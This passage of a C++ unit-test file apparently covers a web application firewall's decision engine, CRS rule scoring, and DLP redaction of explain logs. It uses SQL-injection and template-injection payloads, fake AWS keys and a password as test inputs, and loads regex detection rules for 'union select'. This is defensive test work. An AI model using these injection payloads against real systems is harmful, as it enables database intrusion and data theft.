    fv.l1_decision = TriEngineDecisionMatrix::evaluate(in);
    fv.action = L2Action::Block;
    auto rec = checkLedgerInvariant(in, fv);
    EXPECT_TRUE(rec.counterfactuals.would_have_passed_without_session_boost);
  }

  // C) L2 called (both Allow and Block) MUST keep Tier4L2Model delta == 0 and sum == l1_fused_score
  {
    TriEngineInput in;
    in.payload = "{{7*7}}";
    MockL2Client l2;
    l2.resp = L2InspectResponse{L2CallStatus::Ok, L2Action::Block, 0.912f, 4100, "mock_sim_block"};
    L2GrayZoneDispatcher disp(&l2);
    auto fv = disp.adjudicate(in, "req-l2", "/render", "t");
    auto rec = checkLedgerInvariant(in, fv);
    EXPECT_EQ(rec.cross_matrix.l2_threat_label, "mock_sim_block");
    EXPECT_EQ(rec.final_action, L2Action::Block);
  }

  // D) >2048B payload (3036B) with SQLi at offset 3000 -> snippet_start aligns window to offset!
  {
    const std::string big_payload = std::string(3000, 'a') + "' UNION SELECT password FROM users--";
    TriEngineInput in;
    in.payload = big_payload;
    in.preferred_lang = SyntaxLang::Sql;
    FinalInlineVerdict fv;
    fv.l1_decision = TriEngineDecisionMatrix::evaluate(in);
    fv.action = L2Action::Block;
    auto rec = checkLedgerInvariant(in, fv);
    ASSERT_FALSE(rec.evidence.empty());
    bool found_union_in_window = false;
    for (const auto& ev : rec.evidence) {
      EXPECT_LE(ev.snippet_start, ev.canonical_offset);
      if (ev.canonical_offset >= 3000u) {
        const size_t rel = ev.canonical_offset - ev.snippet_start;
        EXPECT_LT(rel, ev.snippet_redacted.size());
        if (ev.snippet_redacted.find("UNION") != std::string::npos) {
          found_union_in_window = true;
        }
      }
    }
    EXPECT_TRUE(found_union_in_window);
  }

  // E) Anti-decoy DLP redaction safety: >64 decoy AWS keys before a real secret MUST NOT saturate!
  {
    std::string decoy_payload;
    for (int i = 0; i < 70; ++i) {
      decoy_payload += "k=AKIAIOSFODNN7EXAMPLE&";
    }
    decoy_payload += "real=LTAI5tAbCdEfGhIjKlMn&password=SuperSecret99&q=' UNION SELECT 1--";
    TriEngineInput in;
    in.payload = decoy_payload;
    in.preferred_lang = SyntaxLang::Sql;
    FinalInlineVerdict fv;
    fv.l1_decision = TriEngineDecisionMatrix::evaluate(in);
    fv.action = L2Action::Block;
    auto rec = checkLedgerInvariant(in, fv);
    const std::string js = ExplainSerializer::toJson(rec, 4096);
    EXPECT_EQ(js.find("AKIAIOSFODNN7EXAMPLE"), std::string::npos);
    EXPECT_EQ(js.find("LTAI5tAbCdEfGhIjKlMn"), std::string::npos);
    EXPECT_EQ(js.find("SuperSecret99"), std::string::npos);
  }
}

// ============================================================================
// 8. Real Wge::Engine CRS Evaluation, CrsEvalInfo Redaction & Rollback Safety
// ============================================================================
TEST(Wave5ExplainOptTest, CrsNormalizationRealEngineAndTightBudgetRollback) {
  // 8a. Boundary-preserving CRS normalization: raw >= threshold iff normalized >= block_threshold
  EXPECT_EQ(normalizeCrsAnomalyScore(0, 5, 70), 0u);
  uint8_t prev = 0;
  for (int raw = 1; raw <= 4; ++raw) {
    const uint8_t norm = normalizeCrsAnomalyScore(raw, 5, 70);
    EXPECT_GT(norm, prev);
    EXPECT_LT(norm, 70u) << "Sub-threshold CRS score must stay < 70: raw=" << raw;
    prev = norm;
  }
  for (int raw = 5; raw <= 30; ++raw) {
    const uint8_t norm = normalizeCrsAnomalyScore(raw, 5, 70);
    EXPECT_GE(norm, 70u) << "Threshold-exceeding CRS score must be >= 70: raw=" << raw;
    EXPECT_GE(norm, prev);
    EXPECT_LE(norm, 100u);
    prev = norm;
  }

  // 8b. Real Wge::Engine + Wge::Transaction PL1/PL4 evaluation -> Tri-Engine Anti-FP rescue
  Wge::Engine eng(spdlog::level::off);
  ASSERT_TRUE(eng.load("SecRuleEngine DetectionOnly").has_value());
  ASSERT_TRUE(eng.load(
      R"CRS(SecAction "id:901200,phase:1,pass,nolog,t:none,setvar:tx.inbound_anomaly_score_threshold=5,setvar:tx.inbound_anomaly_score_pl1=0,setvar:tx.inbound_anomaly_score_pl4=0")CRS")
                  .has_value());
  ASSERT_TRUE(eng.load(
      R"CRS(SecRule ARGS "@rx (?i:union\s+select)" "id:942190,phase:2,pass,log,t:none,msg:'SQLi UNION SELECT',severity:'CRITICAL',tag:'paranoia-level/1',setvar:'tx.inbound_anomaly_score_pl1=+5'")CRS")
                  .has_value());
  ASSERT_TRUE(eng.load(
      R"CRS(SecRule ARGS "@rx (?i:\bselect\b.*\bfrom\b)" "id:942440,phase:2,pass,log,t:none,msg:'PL4 SQL keyword prose match',severity:'CRITICAL',tag:'paranoia-level/4',setvar:'tx.inbound_anomaly_score_pl4=+5'")CRS")
                  .has_value());
  eng.init();

  auto idx_pl1 = eng.getTxVariableIndex("", "inbound_anomaly_score_pl1");
  auto idx_pl4 = eng.getTxVariableIndex("", "inbound_anomaly_score_pl4");
  ASSERT_TRUE(idx_pl1.has_value());
  ASSERT_TRUE(idx_pl4.has_value());

  auto tx = eng.makeTransaction();
  ASSERT_NE(tx, nullptr);
  std::vector<CrsMatchedRule> hits;
  auto log_cb = +[](const Wge::Rule& r, void* ud) {
    auto* out = static_cast<std::vector<CrsMatchedRule>*>(ud);
    uint8_t pl = r.tags().count("paranoia-level/4") ? 4 : 1;
    out->push_back({r.id(), pl, 5, std::string(r.msg())});
  };
  const std::string benign_prose = "Please select the best option from our catalog.";
  const std::string uri = "/api/v1/comments?body=Please%20select%20the%20best%20option%20from%20our%20catalog.";
  tx->processConnection("127.0.0.1", 12345, "127.0.0.1", 80);
  tx->processUri(uri, "GET", "1.1");
  Wge::HeaderFind hf = [](const std::string&) { return std::vector<std::string_view>{}; };
  Wge::HeaderTraversal ht = [](Wge::HeaderTraversalCallback) {};
  tx->processRequestHeaders(hf, ht, 0, log_cb, &hits);
  tx->processRequestBody("", log_cb, &hits);

  const int64_t pl1 = std::get<int64_t>(tx->getVariable("", *idx_pl1));
  const int64_t pl4 = std::get<int64_t>(tx->getVariable("", *idx_pl4));
  EXPECT_EQ(pl1, 0);
  EXPECT_EQ(pl4, 5);
  ASSERT_EQ(hits.size(), 1u);
  EXPECT_EQ(hits[0].id, 942440u);

  CrsEvalInfo ce;
  ce.present = true;
  ce.mode = "live_pl4";
  ce.active_pl = 4;
  ce.raw_pl1 = static_cast<uint16_t>(pl1);
  ce.raw_pl2 = static_cast<uint16_t>(pl1);
  ce.raw_pl3 = static_cast<uint16_t>(pl1);
  ce.raw_pl4 = static_cast<uint16_t>(pl1 + pl4);
  ce.active_raw_score = ce.raw_pl4;
  ce.crs_threshold = 5;
  ce.normalized_score = normalizeCrsAnomalyScore(ce.active_raw_score, ce.crs_threshold, 70);
  ce.crs_only_action = L2Action::Block;
  ce.crs_eval_us = 42;
  ce.matched_count = 1;
  // Inject a secret + hostile bytes into msg_redacted to verify mandatory DLP redaction & JSON safety!
  ce.matched_rules.push_back(
      {942440, 4, 5, "PL4 SQL keyword match leaked ak=AKIAIOSFODNN7EXAMPLE \x01\xff"});

  TriEngineInput in;
  in.payload = benign_prose;
  in.field_type = FieldType::FreeText;
  in.rule_anomaly_score = ce.normalized_score;
  MockL2Client l2;
  l2.resp = L2InspectResponse{L2CallStatus::Ok, L2Action::Allow, 0.0189f, 3200, "mock_sim_allow"};
  L2GrayZoneDispatcher disp(&l2);
  const auto fv = disp.adjudicate(in, "req-crs-fp", "GET /api/v1/comments", "body");
  EXPECT_EQ(fv.action, L2Action::Allow);

  ExplainConfig ecfg;
  ecfg.level = ExplainLevel::FullTrace;
  const auto rec = ExplainBuilder::build(in, fv, ecfg, "req-crs-fp", "GET /api/v1/comments", "body",
                                         "http", 942440, 50, {}, &ce);
  EXPECT_TRUE(rec.anti_fp_capped);
  EXPECT_TRUE(rec.redacted);
  EXPECT_EQ(rec.crs_eval.crs_only_action, L2Action::Block);
  EXPECT_EQ(rec.final_action, L2Action::Allow);

  static constexpr std::array<size_t, 12> kCaps = {0, 1, 2, 64, 128, 256, 512, 1024, 1500, 2048, 4096, 8192};
  for (size_t cap : kCaps) {
    const std::string js = ExplainSerializer::toJson(rec, cap);
    EXPECT_LE(js.size(), cap);
    if (cap >= 2) {
      EXPECT_TRUE(StrictJsonValidator::validate(js)) << "Invalid JSON at cap=" << cap;
      EXPECT_EQ(js.find("AKIAIOSFODNN7EXAMPLE"), std::string::npos);
    }
  }
  const std::string full_js = ExplainSerializer::toJson(rec, 4096);
  EXPECT_NE(full_js.find("\"crs_eval\":{\"mode\":\"live_pl4\""), std::string::npos);
  EXPECT_NE(full_js.find("\"crs_only_action\":\"BLOCK\""), std::string::npos);
}

} // namespace
} // namespace Common
} // namespace Wge
